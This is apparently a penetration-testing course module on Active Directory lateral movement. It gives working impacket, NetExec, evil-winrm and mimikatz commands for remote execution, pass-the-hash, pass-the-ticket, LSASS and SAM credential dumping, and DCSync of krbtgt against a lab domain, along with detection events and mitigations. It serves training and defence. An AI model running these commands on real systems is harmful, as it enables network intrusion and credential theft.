# Lateral Movement in Active Directory

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 19 · Level 200 (OSCP)

> Official description: *Move laterally in Active Directory environments, expand your control, and
> achieve your penetration testing objectives with post-exploitation techniques and tools.*

This is the final PEN-200 module and the payoff for the whole Active Directory chain. Module 17 taught
you to **enumerate** the domain — users, groups, sessions, ACLs, Kerberos service accounts, the shape of
the attack graph with PowerView and BloodHound. Module 18 taught you to **attack authentication** — to
walk away with *credential material*: cleartext passwords, NTLM hashes, cracked Kerberoast/AS-REP
hashes, and Kerberos tickets. This module answers the next question: **you hold a credential — now what?**
Lateral movement is the act of turning *one* set of credentials into code execution on *another* host,
repeating until you own an account that controls the whole domain.

The mental model is a loop, and it almost never changes:

```
  foothold  ->  enumerate (whoami /groups, BloodHound)  ->  find a credential or a path
     ^                                                               |
     |                                                               v
  loot the new host  <--  execute remotely on the next host  <--  authenticate as that credential
  (hashes, tickets,         (WMI / WinRM / PsExec / DCOM)         (password, PtH, PtT, overpass)
   cleartext, LAPS)
```

Each hop you (a) hold a credential, (b) find a host where that credential is a local admin (credential
reuse is the attacker's best friend — admins reuse passwords across tiers constantly), (c) use a
**remote-execution protocol** to run code there, and (d) **loot** that host for the *next* credential.
Eventually one hop lands you a credential that is a member of **Domain Admins** or can replicate the
directory, and the loop terminates in **domain dominance**. On the OSCP exam the AD set is graded on
exactly this: a simulated breach on one host, then lateral movement across three machines to a domain
objective.

A theme worth stating up front: in a Windows domain you frequently do **not** need to crack a password
to use it. NTLM accepts the **hash** in place of the password (pass-the-hash); Kerberos accepts a
**ticket** you stole or a hash you convert into a ticket (pass-the-ticket / overpass-the-hash). "Crack
it" is one option; "use it as-is" is usually faster and quieter. Everything in this module runs **only on
a local AD lab you own** (see `lab/`), built from free Windows Evaluation media. You never point any of
this at a machine you do not control.

## Learning objectives

By the end of this module you should be able to:

1. **Execute code remotely with a valid credential** across the four protocols that matter on the exam —
   **WMI** (`wmiexec`, port 135 + dynamic DCOM), **WinRM** (`evil-winrm`/`winrs`, 5985/5986), **SMB
   service-create** (`psexec`/`smbexec`, 445), and **DCOM** (MMC20/ShellWindows, 135) — and explain the
   footprint and artifacts of each.
2. **Pass-the-Hash (PtH):** authenticate to a remote host using only an account's **NTLM hash** over
   NTLM, with Impacket (`-hashes`), `evil-winrm -H`, and CrackMapExec/NetExec, and explain *why* NTLM
   lets a hash stand in for the password.
3. **Pass-the-Ticket and Overpass-the-Hash (PtT):** reuse a stolen Kerberos **TGT/TGS**, and convert an
   NTLM/AES key into a TGT (`mimikatz sekurlsa::pth`, Impacket `getTGT.py`), then inject or export the
   ticket and authenticate with Kerberos.
4. **Reuse and harvest credentials along a chain:** dump LSASS/SAM/LSA secrets and DPAPI on each host you
   own, read **LAPS** passwords when your account is granted them, and recognise credential-reuse paths
   from BloodHound.
5. **Reach domain dominance:** explain and perform **DCSync** (`secretsdump`/`lsadump::dcsync`) to
   replicate the `krbtgt` and Domain Admin hashes once you control a principal with directory-replication
   rights, and state at a high level what a **Golden Ticket** then buys an attacker.
6. **Detect and mitigate lateral movement:** map each technique to its Windows event IDs and telemetry,
   and apply tiered administration, LAPS, Credential Guard, and the Protected Users group as defences.

## Background

### Why a credential works on more than one machine

Active Directory is a *single sign-on* system by design: a domain account is meant to authenticate to
every machine that trusts the domain. The attacker inherits that convenience. Two protocols carry
authentication in a Windows domain, and both have properties the attacker exploits.

**NTLM** is a challenge-response protocol. The server sends a challenge; the client proves it knows the
account's secret by encrypting the challenge with the **NT hash** (the MD4 of the UTF-16 password). The
cleartext password is never needed at the moment of authentication — only the hash is. That single fact
is the whole basis of **pass-the-hash**: if you have the NT hash, you can complete NTLM authentication
without ever knowing or cracking the password.

**Kerberos** is ticket-based. The client proves its identity to the **Key Distribution Center** (the DC)
once, receives a **Ticket Granting Ticket (TGT)**, and thereafter presents the TGT to request
**service tickets (TGS)** for individual services (CIFS, HOST, HTTP, etc.) without re-entering
credentials. The client's long-term key — derived from the password (RC4 = the NT hash, or AES) — is used
only to request the initial TGT. This gives the attacker two reuse primitives: steal a **ticket** already
minted in memory and replay it (**pass-the-ticket**), or use the account's **key/hash** to request a
fresh TGT yourself (**overpass-the-hash**, a.k.a. pass-the-key).

```
   NTLM (challenge/response)                 Kerberos (tickets)
   -------------------------                 ------------------
   client --- NEGOTIATE ----> server         client --AS-REQ (enc w/ NT or AES key)--> KDC(DC)
   client <-- CHALLENGE ----- server         client <----------- TGT ------------------ KDC
   client -- RESPONSE ------> server         client --TGS-REQ (present TGT)-----------> KDC
     (response = f(challenge, NT hash))       client <----------- TGS ------------------ KDC
                                              client --AP-REQ (present TGS)-----------> service
   PtH: attacker supplies NT hash directly    PtT: replay stolen TGT/TGS
                                              OPtH: use NT/AES key to request own TGT
```

### What "admin on that box" means for execution

To run code remotely you generally need to be a **local administrator** on the target (or hold a specific
right, e.g. being in the **Remote Management Users** group for WinRM, or **Distributed COM Users** for
some DCOM objects). The commonest lateral path is therefore: *account X is a local admin on host Y*. That
happens because of (1) a **domain** account in the local Administrators group of many machines, (2) the
**same local admin password** set on many machines (the LAPS problem before LAPS), and (3) a privileged
user who logged on to a box you already own and left their credentials in memory. BloodHound's
`AdminTo`, `HasSession`, and `CanRDP` edges are precisely this map.

### The tier/loop and where it ends

```
  WORKSTATION01  ->  FILESERVER  ->  DC01
   (user: jadams)     (user: svc_sql    (Domain Admin found in LSASS,
    local admin via     is local admin;    or DCSync with replication rights
    reused creds)       DA had a session)  -> dump krbtgt -> own the domain)
```

The chain ends when you control any of: a member of **Domain Admins / Enterprise Admins**, an account
with **DS-Replication-Get-Changes / -All** rights (DCSync), or the **DC computer account / krbtgt** key
(Golden Ticket). From there the whole domain is yours.

## Technique walkthroughs

> Throughout, the lab uses domain `corp.local`, DC `DC01` (`192.168.57.10`), member server `FILES01`
> (`192.168.57.20`), and Kali at `192.168.57.5`. Replace names/IPs with your lab's. Commands are shown
> with Impacket and NetExec (the maintained successor to CrackMapExec) because they run from Kali; the
> Windows-native equivalents are noted so you recognise them in logs and on a jump host.

### 1. Remote execution with a known password — the four protocols

Say Module 18 recovered the cleartext of `jadams`, who is a local admin on `FILES01`. Any of these gives
you code execution. They differ in *footprint*, which matters for both stealth and detection.

**SMB / service-create (PsExec-style), TCP 445.** Impacket's `psexec.py` uploads a service binary to
`ADMIN$`, creates and starts a Windows **service** to run it as SYSTEM, and relays I/O over a named pipe.
It is loud (new service, file write to `ADMIN$`) but gives a **SYSTEM** shell directly.

```bash
impacket-psexec corp.local/jadams:'Autumn2026!'@192.168.57.20
# -> C:\Windows\system32> whoami   ->  nt authority\system
```

`smbexec.py` is the quieter cousin: no uploaded binary, it runs each command via a temporary service that
writes output to a share — a semi-interactive shell, still a service-create event.

**WMI, TCP 135 + dynamic high port.** `wmiexec.py` executes commands via **Win32_Process.Create** over
DCOM and reads output from a share. No service is created and no binary is dropped, so it is quieter than
PsExec; it runs in the **context of the calling user** (not SYSTEM) by default.

```bash
impacket-wmiexec corp.local/jadams:'Autumn2026!'@192.168.57.20
# Windows-native equivalent you'll see on jump hosts:
#   wmic /node:192.168.57.20 /user:corp\jadams process call create "cmd /c ..."
```

**WinRM, TCP 5985 (HTTP) / 5986 (HTTPS).** Windows Remote Management is PowerShell remoting. If your
account is a local admin **or** in **Remote Management Users**, `evil-winrm` gives a clean PowerShell
session — the most comfortable interactive shell and often the exam's intended path.

```bash
evil-winrm -i 192.168.57.20 -u jadams -p 'Autumn2026!'
# Windows-native: Enter-PSSession -ComputerName FILES01 ; or winrs -r:FILES01 cmd
```

**DCOM, TCP 135.** Certain DCOM objects expose methods that run processes — e.g.
`MMC20.Application.Document.ActiveView.ExecuteShellCommand`, or `ShellWindows`/`ShellBrowserWindow`.
Impacket's `dcomexec.py` wraps this. It is the most obscure of the four and useful when 445/5985 are
filtered but 135 is open.

```bash
impacket-dcomexec -object MMC20 corp.local/jadams:'Autumn2026!'@192.168.57.20
```

**Spray a credential across the subnet** to find *where* it is admin before you pick a protocol —
NetExec is the workhorse:

```bash
netexec smb 192.168.57.0/24 -u jadams -p 'Autumn2026!'
#  (Pwn3d!) next to a host means jadams is a local admin there.
netexec winrm 192.168.57.0/24 -u jadams -p 'Autumn2026!'   # where WinRM is usable
```

### 2. Pass-the-Hash — no password required

Module 18 (or looting a host) often yields an **NT hash**, not a cleartext. Because NTLM authenticates
with the hash, you pass it directly. Impacket's `-hashes LMHASH:NTHASH` (LM is usually blank, so
`:` + the NT hash):

```bash
# Spray the hash to find admin access, then get a shell
netexec smb 192.168.57.0/24 -u Administrator -H 2b576acbe6bcfda7294d6bd18041b8fe
impacket-psexec -hashes :2b576acbe6bcfda7294d6bd18041b8fe corp.local/Administrator@192.168.57.20
impacket-wmiexec -hashes :2b576acbe6bcfda7294d6bd18041b8fe corp.local/Administrator@192.168.57.20
evil-winrm -i 192.168.57.20 -u Administrator -H 2b576acbe6bcfda7294d6bd18041b8fe
```

The classic case is the **local `Administrator` RID-500 hash** recovered from one SAM database working on
*every* machine that shares that local admin password — one dumped hash, the whole fleet. (This is the
exact problem **LAPS** was built to kill; see Detection and mitigation.)

> **Note on built-in Administrator (RID 500).** PtH to the local `Administrator` works even with UAC
> remote restrictions, which block *other* local admins over the network. For a **domain** account's
> hash, prefer Kerberos/overpass-the-hash where possible — many hardened environments restrict NTLM.

### 3. Overpass-the-Hash and Pass-the-Ticket — moving with Kerberos

**Overpass-the-Hash (pass-the-key)** turns an NT or AES key into a legitimate Kerberos TGT, so your
*subsequent* movement looks like normal Kerberos rather than NTLM. From Kali:

```bash
# Request a TGT using the hash; writes a .ccache
impacket-getTGT corp.local/jadams -hashes :B4B9B02E6F09A9BD760F388B67351E2B
export KRB5CCNAME=jadams.ccache
# Now use -k (use ccache) with any Impacket tool
impacket-psexec -k -no-pass corp.local/jadams@files01.corp.local
```

On a Windows host you already control, **Mimikatz** does the same in-memory and spawns a process holding
the ticket:

```
sekurlsa::pth /user:jadams /domain:corp.local /ntlm:B4B9B02E... /run:powershell.exe
```

**Pass-the-Ticket** replays a *ticket you stole* rather than one you minted. Dump tickets from a host you
own and reuse them:

```
mimikatz # sekurlsa::tickets /export      # dumps .kirbi tickets from LSASS
mimikatz # kerberos::ptt [0;abc123]-2-0-...-jadams@krbtgt-CORP.LOCAL.kirbi
klist                                      # confirm the injected ticket
```

With a TGT in hand, `klist` shows it and any Kerberos-aware tool (`dir \\files01\c$`, `winrs`, PsExec
with `-k`) will use it. The key enabler for overpass-the-hash is **DNS and the SPN/hostname** — Kerberos
needs the target's name, not just its IP, so target `files01.corp.local`, not `192.168.57.20`.

### 4. Harvesting the next credential on each host you own

Lateral movement is a *looting* loop; each hop you dump secrets to feed the next. Remotely, with admin:

```bash
# SAM (local accounts) + LSA secrets + cached domain creds + (optionally) LSASS, over SMB
impacket-secretsdump corp.local/jadams:'Autumn2026!'@192.168.57.20
netexec smb 192.168.57.20 -u jadams -p 'Autumn2026!' --sam --lsa
netexec smb 192.168.57.20 -u jadams -p 'Autumn2026!' -M lsassy    # parse LSASS for logged-on creds
```

On the host interactively, **Mimikatz** reads cleartext/hashes/tickets of *everyone currently or recently
logged on* — this is how a Domain Admin who RDP'd to a server hands you the domain:

```
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords      # NT hashes, sometimes cleartext (wdigest), of live sessions
```

**LAPS**: if your compromised user is *delegated read* on a computer's LAPS attribute, the local admin
password is simply an LDAP attribute you can read — a legitimate credential, no cracking:

```bash
netexec ldap 192.168.57.10 -u jadams -p 'Autumn2026!' -M laps
# legacy attribute ms-Mcs-AdmPwd ; Windows LAPS uses msLAPS-Password (JSON)
```

Feed whatever you recover back into step 1/2/3 against the next host. BloodHound tells you *which* next
host is worth the hop (`AdminTo`, `HasSession`, `MemberOf`).

### 5. Reaching domain dominance — DCSync (high level)

The loop ends when you control a principal with the directory-replication rights
**DS-Replication-Get-Changes** and **DS-Replication-Get-Changes-All** — Domain Admins and Domain
Controllers have them by default, and they are sometimes mis-delegated to service accounts. With them you
can ask a DC to **replicate** account secrets to you *as if you were another DC* — the **DCSync** attack.
You never log on to the DC; you use the **Directory Replication Service (MS-DRSR)** protocol the way a
real DC would.

```bash
# Replicate one account (the crown jewel: krbtgt), or -just-dc for everything
impacket-secretsdump corp.local/dadmin:'DA_Password!'@192.168.57.10 -just-dc-user corp.local/krbtgt
impacket-secretsdump -hashes :<dadmin-nt-hash> corp.local/dadmin@192.168.57.10 -just-dc
```

On Windows: `lsadump::dcsync /domain:corp.local /user:krbtgt`.

Why `krbtgt` matters: its hash is the key that signs **every** TGT in the domain. Holding it lets an
attacker forge a **Golden Ticket** — a self-made TGT for any user (including a non-existent "Domain
Admin") valid until the krbtgt password is rotated **twice**. That is full, persistent domain dominance.
At PEN-200 level you need to *perform DCSync to dump the hashes* and *explain* what a Golden Ticket then
provides; forging and persistence are developed further in PEN-300. Dumping every domain hash with
`-just-dc` (including Domain Admins) is itself proof of total compromise and the usual "own the domain"
objective.

## Tools reference

| Tool | Purpose | Key flags | One-line example |
|------|---------|-----------|------------------|
| `impacket-psexec` | SMB service-create → SYSTEM shell | `-hashes :NT`, `-k -no-pass` | `impacket-psexec corp.local/jadams@10.0.0.5` |
| `impacket-wmiexec` | WMI (DCOM) exec, no service, user context | `-hashes`, `-k` | `impacket-wmiexec -hashes :NT corp.local/adm@host` |
| `impacket-smbexec` | SMB exec via temp service, quieter | `-hashes`, `-k` | `impacket-smbexec corp.local/jadams@10.0.0.5` |
| `impacket-dcomexec` | DCOM (MMC20/ShellWindows) exec | `-object MMC20`, `-hashes` | `impacket-dcomexec -object MMC20 corp.local/jadams@host` |
| `evil-winrm` | Interactive WinRM PowerShell | `-H NTHASH`, `-i -u -p`, `-r` (Kerberos) | `evil-winrm -i 10.0.0.5 -u adm -H <nt>` |
| `netexec` (nxc) | Spray creds/hashes, enum admin, modules | `-u -p` / `-H`, `--sam --lsa`, `-M lsassy/laps` | `netexec smb 10.0.0.0/24 -u adm -H <nt>` |
| `impacket-secretsdump` | Dump SAM/LSA/LSASS and **DCSync** | `-just-dc[-user]`, `-hashes`, `-sam -system` | `impacket-secretsdump corp.local/da@dc -just-dc` |
| `impacket-getTGT` | Overpass-the-hash → .ccache TGT | `-hashes`, `-aesKey` | `impacket-getTGT corp.local/jadams -hashes :NT` |
| `mimikatz` | On-host: dump creds/tickets, PtH, PtT, DCSync | `sekurlsa::logonpasswords`, `::pth`, `kerberos::ptt`, `lsadump::dcsync` | `sekurlsa::logonpasswords` |
| `winrs` / `Enter-PSSession` | Native Windows remote exec (jump host) | `-r:HOST`, `-ComputerName` | `winrs -r:FILES01 cmd` |

`export KRB5CCNAME=file.ccache` before any `-k` Impacket command; `klist` lists cached tickets on both
Linux and Windows.

## Common pitfalls

- **Targeting an IP for Kerberos.** Kerberos authenticates to a **SPN** built from the hostname. `-k`
  against `192.168.57.20` fails with `KRB_AP_ERR_...`; use `files01.corp.local` and make sure Kali
  resolves it (`/etc/hosts` or `--dns-server` pointing at the DC).
- **Clock skew.** Kerberos rejects tickets if the client clock differs from the DC by more than ~5
  minutes (`KRB_AP_ERR_SKEW`). `sudo ntpdate <DC>` / `sudo rdate -n <DC>` before PtT.
- **Confusing LM:NT syntax.** `-hashes` wants `LMHASH:NTHASH`. Modern systems have no LM hash — leave it
  blank: `-hashes :<32-hex-NT>`. Pasting the full `user:rid:lm:nt:::` line from secretsdump fails.
- **UAC remote restriction / "admin but access denied".** A *non-RID-500* local admin is filtered over
  the network by `LocalAccountTokenFilterPolicy`. The built-in `Administrator` (RID 500) is exempt — PtH
  to it works where a cloned local admin does not. For domain accounts this does not apply.
- **Expecting SYSTEM from wmiexec.** `wmiexec`/`dcomexec` run as the *calling user*, not SYSTEM. Only
  `psexec`/`smbexec` give SYSTEM (they create a service). If you need SYSTEM for LSASS, use PsExec or
  escalate locally (Module 13).
- **NTLM disabled.** Hardened domains block NTLM; PtH then fails and you must use Kerberos
  (overpass-the-hash / PtT). Recognise the LDAP/channel-binding errors for what they are.
- **Dumping LSASS trips Defender.** `sekurlsa::logonpasswords` and lsassy touch LSASS and are heavily
  signatured. In the lab Defender is disabled by setup; understand that in the real world this is a
  detection event (see below) and often needs evasion from Module 11.
- **Looping without looting.** The commonest student failure is getting a shell and stopping. *Every*
  host you land on — dump SAM/LSA/LSASS/DPAPI/LAPS and check BloodHound before moving. The credential for
  the next hop is almost always already on the box you just took.

## Detection and mitigation

Lateral movement is noisy if you are watching for it. Map each technique to telemetry, then raise the
cost of the whole loop.

**Telemetry and event IDs (defender's view).**

| Technique | Primary signals |
|-----------|-----------------|
| PsExec / service-create | Security **4697** / System **7045** (service installed), **5145** (`ADMIN$`/named-pipe `\PSEXESVC` access), **4624 Type 3** |
| WMI exec | Microsoft-Windows-WMI-Activity/Operational **5857/5860/5861**, Security **4688** with parent `WmiPrvSE.exe` |
| WinRM | Security **4624 Type 3** to `wsmprovhost.exe`; WinRM/Operational **91/168**; parent `wsmprovhost.exe` |
| DCOM exec | **4688** with parent `mmc.exe`/`explorer.exe` spawning `cmd`/`powershell`; DCOM **10028** |
| Pass-the-Hash | **4624 Type 3**, NTLM package, on accounts that should use Kerberos; mass **4625** during spraying |
| Overpass / PtT | **4768** (TGT) with RC4 (etype 0x17) where AES is expected; **4769** for unusual services; **4648** (explicit creds) |
| DCSync | Directory-service replication from a **non-DC** host — **4662** with the `DS-Replication-Get-Changes` GUID by a non-DC principal; the single highest-value alert here |
| Credential theft | LSASS handle access **4656/4663** / Sysmon **10** targeting `lsass.exe`; Sysmon **1** for mimikatz-like binaries |

Sysmon (process creation **1**, network **3**, LSASS access **10**) and a baseline of *normal* admin
behaviour turn these into high-fidelity alerts.

**Mitigations.**

- **Tiered administration.** Separate Tier 0 (DCs, domain admins), Tier 1 (servers), Tier 2
  (workstations) accounts; a Tier 2 admin credential must never log on to a Tier 0 asset. This directly
  breaks the "a DA logged on to my workstation" hand-off. Enforce with **Authentication Policies / Silos**
  and logon-restriction GPOs.
- **LAPS** (Windows LAPS). Randomise and rotate every machine's **local Administrator password**, so one
  dumped SAM hash unlocks exactly one host — killing fleet-wide PtH with the RID-500 hash. Audit who is
  delegated read on the LAPS attribute.
- **Credential Guard** (VBS-isolated LSASS) and **Protected Users** group — stop secrets from sitting in
  LSASS in reusable form, disable NTLM/DES/RC4 and unconstrained delegation for those members, and shorten
  TGT lifetime. Set **Restricted Admin** mode for RDP so no reusable creds land on the remote host.
- **Disable/restrict NTLM** where possible and prefer Kerberos with **AES**; alert on RC4 TGTs. Enforce
  **SMB signing** and channel binding to blunt relay.
- **Reduce local-admin sprawl and clean up ACLs.** Remove unnecessary `AdminTo` edges; audit and strip
  mis-delegated replication rights so no service account can DCSync. Treat BloodHound's shortest-path-to-DA
  as a hardening worklist.
- **Protect the DC and krbtgt.** Monitor replication from non-DCs (the DCSync alert above); rotate the
  **krbtgt** password twice on a schedule and after any suspected compromise to invalidate Golden Tickets.

## Key takeaways

- Lateral movement is a **loop**: hold a credential → find where it is admin → execute remotely → loot the
  next credential → repeat until you hold Domain Admin / replication rights.
- You rarely need the **cleartext**: NTLM takes the **hash** (PtH), Kerberos takes a **ticket** (PtT) or a
  hash you convert to a ticket (overpass-the-hash).
- The four remote-exec protocols — **PsExec/SMB, WMI, WinRM, DCOM** — differ in footprint: PsExec gives
  SYSTEM but creates a service; WMI/DCOM/WinRM run as the user and are quieter. Pick by what's open and
  what you need.
- **Credential reuse** (shared local admin passwords, DAs logging on to member hosts) is what makes the
  loop short — which is exactly what LAPS and tiered admin are designed to prevent.
- Domain dominance = controlling **Domain Admin**, a **replication-rights** principal (DCSync), or
  **krbtgt** (Golden Ticket). DCSync lets you dump every hash by *pretending to be a DC* without logging
  on to one.
- Every one of these leaves **event-log evidence**; a defender who baselines admin behaviour and watches
  service-create, Type-3 logons, LSASS access, and non-DC replication will see the whole chain.

## Further reading

- MITRE ATT&CK: Lateral Movement **TA0008**; **T1021** Remote Services (.002 SMB/Admin Shares, .006
  WinRM), **T1021.003** DCOM, **T1047** WMI, **T1550.002** Pass-the-Hash, **T1550.003** Pass-the-Ticket,
  **T1003.006** DCSync, **T1558.001** Golden Ticket, **T1078** Valid Accounts.
- Microsoft: *[MS-NLMP]* NTLM Authentication Protocol; *[MS-DRSR]* Directory Replication Service; *[MS-KILE]*
  Kerberos extensions; Windows LAPS docs; Credential Guard and Protected Users documentation; "Securing
  Privileged Access" / tier model guidance.
- Impacket documentation (examples: psexec, wmiexec, smbexec, dcomexec, secretsdump, getTGT); NetExec
  (`netexec`) wiki; `evil-winrm` README.
- BloodHound / SharpHound documentation — edge reference for `AdminTo`, `HasSession`, `CanRDP`,
  `GetChanges`/`GetChangesAll`.
- Benjamin Delpy, Mimikatz wiki (`sekurlsa`, `kerberos`, `lsadump` modules) — reference for the on-host
  techniques above.
- GOAD (Game of Active Directory) by Orange Cyberdefense — free, vulnerable-by-design multi-DC lab for
  practising these paths at scale.
